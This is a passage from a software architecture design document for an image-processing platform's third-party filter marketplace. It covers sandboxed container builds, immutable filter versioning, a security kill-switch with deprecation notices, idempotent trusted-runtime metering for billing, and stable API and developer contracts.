By controlling the base and building from it, we force transparency: the developer's code is the diff on top of our known-good base, and that diff is what we audit (static scan, test suite).

**Developer experience:** Developers write a `Dockerfile.aperture`:
```dockerfile
FROM aperture/base:v1
COPY my_filter.py /app/
RUN pip install pillow==9.5.0
CMD ["python", "/app/my_filter.py"]
```

Platform builds this and enforces that it doesn't change network config, add privileged flags, or otherwise weaken the sandbox.

**Pattern for the team:** Build-from-our-base becomes the pattern for all user-supplied container workloads. Any feature allowing customer Docker images (batch jobs, custom workers) should use this same controlled-base approach for supply-chain security.

---

#### Decision 4: Immutable, Independently Versioned Filters + Runtime Kill-Switch + Migration Flows

**Problem:** Filters evolve, but customers depend on exact, reproducible output, and a filter that passes review can still misbehave at runtime. We need safe evolution *and* an incident response *and* a path to migrate customers off deprecated/vulnerable versions.

**Alternatives:**
- **Immutable semantic versions + customer pinning** + separate host-contract versioning.
- Mutable "latest"/branch aliases — *rejected:* silent updates break reproducibility (same input must yield same output).
- Auto-update-with-rollback — *rejected:* violates deterministic-processing expectations.

**Decision:** Publishing never mutates a version; each `name@major.minor.patch` is an immutable artifact. Customers pin (with optional `latest-within-major` like `blur@1.x`). The **host-runtime contract is versioned separately** from filters so the platform can evolve without breaking published filters. Lifecycle: **Active** → **Maintenance** (security patches only) → **Deprecated** (grace window + notify) → **Archived** (disabled). A **platform-wide kill-switch** can disable any filter version instantly, regardless of customer pins.

**Why separate host-contract versioning is critical:**

The **filter version** is what customers pin: `blur@1.2.3`. The **host-contract version** is what the filter declares compatibility with: `"hostContractVersion": "v1"`.

**Example evolution:**
- **Host-contract v1** (2026): filter sees `/input/image.png`, `/input/params.json`
- **Host-contract v2** (2027): filter sees `/input/image.png`, `/input/params.json`, `/input/metadata.json` (new: image EXIF, dimensions, color space)
- **Filters declare compatibility:** `blur@1.2.3` declares `"hostContractVersion": "v1"`; `blur@2.0.0` declares `"hostContractVersion": "v2"`

**This separation allows:**
- Platform to introduce v2 contract without breaking existing filters (they keep running on v1 runtime)
- Filters to evolve independently (new `blur` versions can target v1 or v2)
- Customers to mix filter versions (pipeline uses `blur@1.2.3` on v1 runtime and `sharpen@3.0.0` on v2 runtime in the same job)

**Without this separation**, adding `/input/metadata.json` would break every published filter (they don't expect that file), forcing a flag day. With it, the platform runs two runtimes in parallel (v1 and v2) during a 6-month overlap window, then retires v1 after all filters have migrated.

**Rationale:** Reproducibility is non-negotiable for image processing — a look built on `blur@1.2.3` must render identically tomorrow, next month, next year.

**Tradeoff accepted:** Supporting several concurrent immutable versions (storage cost, registry management) and running multiple host-contract versions (operational complexity) instead of one mutable latest, in exchange for guaranteed reproducibility and independent platform evolution.

**Submission gate (defense-in-depth, not the primary control):**
1. Static security scan (CodeQL, Snyk)
2. Manifest validation (schema check, params JSON-Schema valid)
3. Build from our hardened base image
4. Run against **test-image suite** inside the sandbox (verifies contract, checks output correctness, measures resource usage)
5. Optional human review for first-time publishers or high-risk submissions
6. Publish immutable version to ECR

**Kill-switch (incident response):**

The platform can disable any filter version instantly via:
```bash
aperture admin disable-filter blur@1.2.3 --reason "CVE-2026-1234: arbitrary code execution" --notify
```

This:
- Marks the version as disabled in the registry
- Stops all new invocations (jobs using it fail-fast with actionable error)
- Notifies all customers with pipelines using that version
- Auto-migrates to a safe version if one exists and is backward-compatible

**Kill-switch is backed by anomaly detection:** The structured invocation records from Decision 1 feed CloudWatch alarms:
- `blur@1.2.3` failure rate spikes to 80% (likely a runtime bug)
- `blur@1.2.3` CPU usage averages 95% (possible cryptomining)
- `blur@1.2.3` consistently outputs 10MB files from 100KB inputs (possible data inflation attack)

These signals trigger human investigation → potential kill-switch.

**Deprecation + Migration (customer-facing):**

When a filter version must be deprecated (security issue, performance regression, developer request), the platform follows a **notification ladder:**

**T-90 days:**
- Email to affected orgs
- In-app banner in pipeline editor
- Marketplace warning badge on the filter version
- API response header: `X-Aperture-Filter-Deprecated: blur@1.2.3; sunset=2026-09-10; replacement=blur@1.3.0`

**T-30 days:**
- Repeat notifications
- Dashboard shows all pipelines using deprecated version
- **One-click migration tool:** validates that `blur@1.3.0`'s params schema is a backward-compatible superset of `blur@1.2.3`'s schema, then offers to clone each pipeline and swap the version. Migrations that pass schema compatibility are auto-applied; breaking changes require manual customer intervention.

**T-7 days:**
- Warning banner on every job submission using the deprecated version

**T-0 (sunset):**
- Version disabled
- Jobs using it fail-fast with structured error: `{"error": "filter_deprecated", "filter": "blur@1.2.3", "replacement": "blur@1.3.0", "reason": "..."}`

**Emergency kill-switch bypasses the ladder:** immediate disable + email + incident-specific guidance (e.g., "blur@1.2.3 disabled due to CVE-XXXX exfiltration risk; all pipelines auto-migrated to blur@1.2.4 which patches the vulnerability").

**Why deprecated versions remain runnable until sunset:** Gives customers time to test the replacement in their workflow, get stakeholder approval for the change, and deploy updated pipeline configs through their release cycle. A forced fire-drill ("your pipelines broke overnight, fix now") is operationally unacceptable for enterprise customers.

**Pattern for the team:** Immutable versioning + separate contract versioning + notification ladder becomes the pattern for all platform artifacts that customers depend on. API endpoints, SDKs, data schemas, runtime environments — anything with external dependents should use this same evolution model.

---

#### Decision 5: Trusted-Runtime Metering with Entitlement-Gated Invocation

**Problem:** Revenue share requires per-execution accounting. The core technical question is *where the usage signal can be trusted to originate* — untrusted code cannot be trusted to report its own usage.

**Alternatives:**
- **Emit one metering event per invocation from the trusted runtime** (not from filter code), recorded to an append-only store; aggregate asynchronously.
- Trust the filter to self-report — *rejected:* it's untrusted and would under/over-report to manipulate billing.
- Parse CloudWatch logs — *rejected:* logs can be sampled/dropped/delayed; not audit-grade.
- Billing-platform call on the hot path — *rejected:* adds an external dependency and latency to every invocation.

**Decision:** The trusted runtime emits a metering event per invocation (filter id+version, org, timestamp, resource usage, terminal status) to an append-only store (DynamoDB with stream to S3 for long-term retention); entitlement is checked **before** invocation (does this org hold a license for this filter version?); events aggregate asynchronously to bill customers and accrue developer share. Metering is **idempotent on terminal success**, keyed by `(imageId, filter-version, jobId)`.

**The flow in detail:**

1. **Pre-invocation entitlement check:**
   ```python
   if not entitlement_service.check(orgId, filterId, version):
       raise Forbidden("Org does not have license for blur@1.2.3")
   ```
   This is the enforcement point — we never run code an org hasn't been granted access to.

2. **Sandbox invocation** (Decision 1 execution)

3. **Post-invocation metering** (trusted runtime, not filter code):
   ```python
   metering_service.record(
       key=(imageId, filterId, version, jobId),  # idempotency key
       orgId=orgId,
       filterId=filterId,
       version=version,
       status="success",  # or "failed"
       resourceUsage={"cpu": "1.2s", "memory": "256MB"},
       timestamp=now()
   )
   ```
   The `key` ensures that if SQS retries the message (at-least-once delivery), we don't double-bill: the same `(imageId, filter-version, jobId)` tuple overwrites the previous record (or is ignored if terminal status already exists).

4. **Asynchronous aggregation** (hourly batch job):
   - Reads metering events from the append-only log
   - Aggregates: per-org usage counts, per-developer execution counts
   - Writes to billing system: customer charges, developer payouts

**Rationale:** Metering integrity is a correctness problem: the count is only trustworthy when produced inside our trust boundary, so untrusted code must never produce it.

**Tradeoff accepted:** Asynchronous aggregation means usage counts are *eventually consistent* (may be 1 hour stale) rather than instantly reflected, in exchange for keeping metering off the hot path (no external billing API call blocking invocation) and making it durable/auditable via an append-only log. Mutable counters cannot settle developer payout disputes ("you owe me for 1M executions" / "our counter shows 900K") — the append-only log is the source of truth that both parties can audit.

**Why idempotent keying is critical:** Scenario A's at-least-once SQS delivery means the same image may be retried multiple times (transient failures). Without idempotent metering, retries would cause double-billing. The idempotency key `(imageId, filter-version, jobId)` ensures that:
- If the filter succeeds the first time, the metering event is recorded.
- If SQS retries and the filter succeeds again, the metering key collides, and we either (a) overwrite with the same data (DynamoDB PUT), or (b) skip the write (DynamoDB conditional write with `attribute_not_exists(key)`).
- Result: exactly-once metering semantics on top of at-least-once execution.

**There is no shared transaction across Lambda and DynamoDB/SQS** (AWS doesn't provide cross-service transactions), so correctness comes from idempotent terminal-success metering, not from a transactional write. This is the same pattern as Scenario A's idempotent job creation (same idempotency key returns original jobId without creating duplicate).

**Revenue flow:**
- **Customer billing:** aggregate per org's usage monthly → invoice: "You used blur@1.2.3 10,000 times at $0.01/use = $100"
- **Developer payout:** aggregate per developer's usage monthly → settle within 15 days of month-end: "Your blur filter was used 500,000 times at $0.008/use = $4,000 (80% revenue share)"
- **Disputes:** append-only log is the authoritative record both parties can audit

**Connection to Scenario A:** Metering is new in Scenario B but rides Scenario A's foundation: the same idempotency key and at-least-once model make it effectively exactly-once. This is cross-scenario coherence: one metering rail across both first-party (Scenario A: platform usage tracking) and third-party (Scenario B: marketplace billing).

**Pattern for the team:** Trusted-runtime metering with idempotent keying becomes the pattern for all billing/audit signals. Any feature requiring tamper-proof accounting (API usage, storage quotas, third-party service consumption) should emit from the trusted runtime, record to append-only log, and key idempotently on the unit of work.

---

## Cross-Scenario Coherence

Scenario A builds an **async, horizontally scalable, per-image-isolated, metered** image pipeline forced by a hard platform ceiling. Scenario B observes that a third-party filter is just an *untrusted* step in that same pipeline and reuses all of it — adding only a **sandbox** (the security boundary), a **narrow contract** (the smallest attack surface), and a **lifecycle** (immutable versioning + kill-switch + trusted metering). Both scenarios optimize for operational simplicity and incremental evolution over premature infrastructure: the least new machinery that solves the actual problem.

---

## Platform Boundary Summary: What External Parties Depend On

This section makes explicit the external-facing contracts where customers, developers, and internal teams depend on Aperture's behavior remaining stable and predictable.

### What Customers Depend On (must remain stable or evolve compatibly)

1. **HTTP API contract (`/v1/jobs`, `/v1/jobs/{jobId}`):** Request/response schemas, status codes, error formats, polling semantics. **Evolution path:** additive changes within `/v1/`; breaking changes ship as `/v2/` with 12-month sunset for `/v1/`.

2. **Presigned-URL upload flow:** The two-step pattern (get URLs → upload → submit job) is customer-visible integration work. **Commitment:** TTL, CORS headers, S3 key structure, error responses are contractual.

3. **Job status semantics:** `pending`, `running`, `completed`, `partial_success`, `failed` are load-bearing states customers key off. **Commitment:** terminal states are final (a `completed` job never transitions to `failed`).

4. **Quota limits:** Free tier: 10 req/s, Pro: 100 req/s. **Commitment:** limits never lowered without 90-day notice.

5. **Idempotency:** Same idempotency key within 24 hours returns original jobId without reprocessing.

### What Third-Party Developers Depend On (marketplace contract)

1. **Filter execution contract (sandbox interface):** Inputs (`/input/image.png`, `/input/params.json`), outputs (`/output/result.png`, `/output/status.json`), exit codes, resource limits. **Commitment:** contract is versioned independently (host-contract v1, v2); filters declare required version; platform runs overlap period (6 months) when introducing new version.

2. **Manifest schema:** `name`, `version`, `params` JSON-Schema, `hostContractVersion`. **Commitment:** backward-compatible additions only; breaking changes ship as new manifest schema version.

3. **Lifecycle:** Active → Maintenance → Deprecated → Archived, with minimum 90-day notice before archived. **Commitment:** T-90/T-30/T-7/T-0 notification ladder followed except for emergency security kill-switches.

4. **Metering and payout:** Usage events aggregate within 24 hours; developer payouts settle within 15 days of month-end. **Commitment:** once recorded, metering events cannot be deleted (dispute resolution adds credit/debit records).

### What Internal Teams Depend On (stable operational interfaces)

1. **Metering events:** Append-only log of `(filterId, version, org, timestamp, status)` is source of truth for revenue and abuse detection. **Commitment:** schema versioned; new fields additive; breaking changes require dual-writes during migration.

2. **Structured logs and correlation IDs:** Every job/image carries `jobId`, `imageId`, `orgId`, `correlationId` through all Lambda invocations, SQS messages, S3 events. **Commitment:** these fields always present and correctly propagated for cross-service tracing.

3. **CloudWatch metrics:** `QueueDepth`, `DLQDepth`, `LambdaDuration`, `JobCompletionRate`, `FilterInvocationFailureRate` drive auto-scaling and incident detection. **Commitment:** metric names/units stable; deprecated metrics have 6-month overlap with replacements.

---

## Evolution Without Breaking: Patterns Used Throughout

- **Versioning by resource:** API versions (`/v1/`), host-contract versions, manifest schema versions evolve independently; no flag-day changes.
- **Additive-only within a version:** new optional fields, new filters, new endpoints are safe; required fields or renamed fields force a version bump.
- **Dual-write/read during migrations:** when changing a fundamental field (e.g., `orgId` → `tenantId`), both are written/read during transition; cutover is staged.
- **Graceful degradation:** unknown enum values (e.g., new job status) are passed through rather than rejected, so old clients tolerate new server behavior.
- **Explicit sunset timelines:** breaking changes announced with dates; customers plan migrations rather than react to outages.
- **Immutability where correctness demands it:** filter versions, metering events, host-contract versions, processed images in S3 — once written, never mutated — eliminates "we changed it and didn't realize who depended on it" incidents.

**This platform-boundary thinking is the difference between an internal tool (where you can SSH in and fix state) and a platform (where customers and developers depend on contracts remaining stable across deployments, regions, and years).**
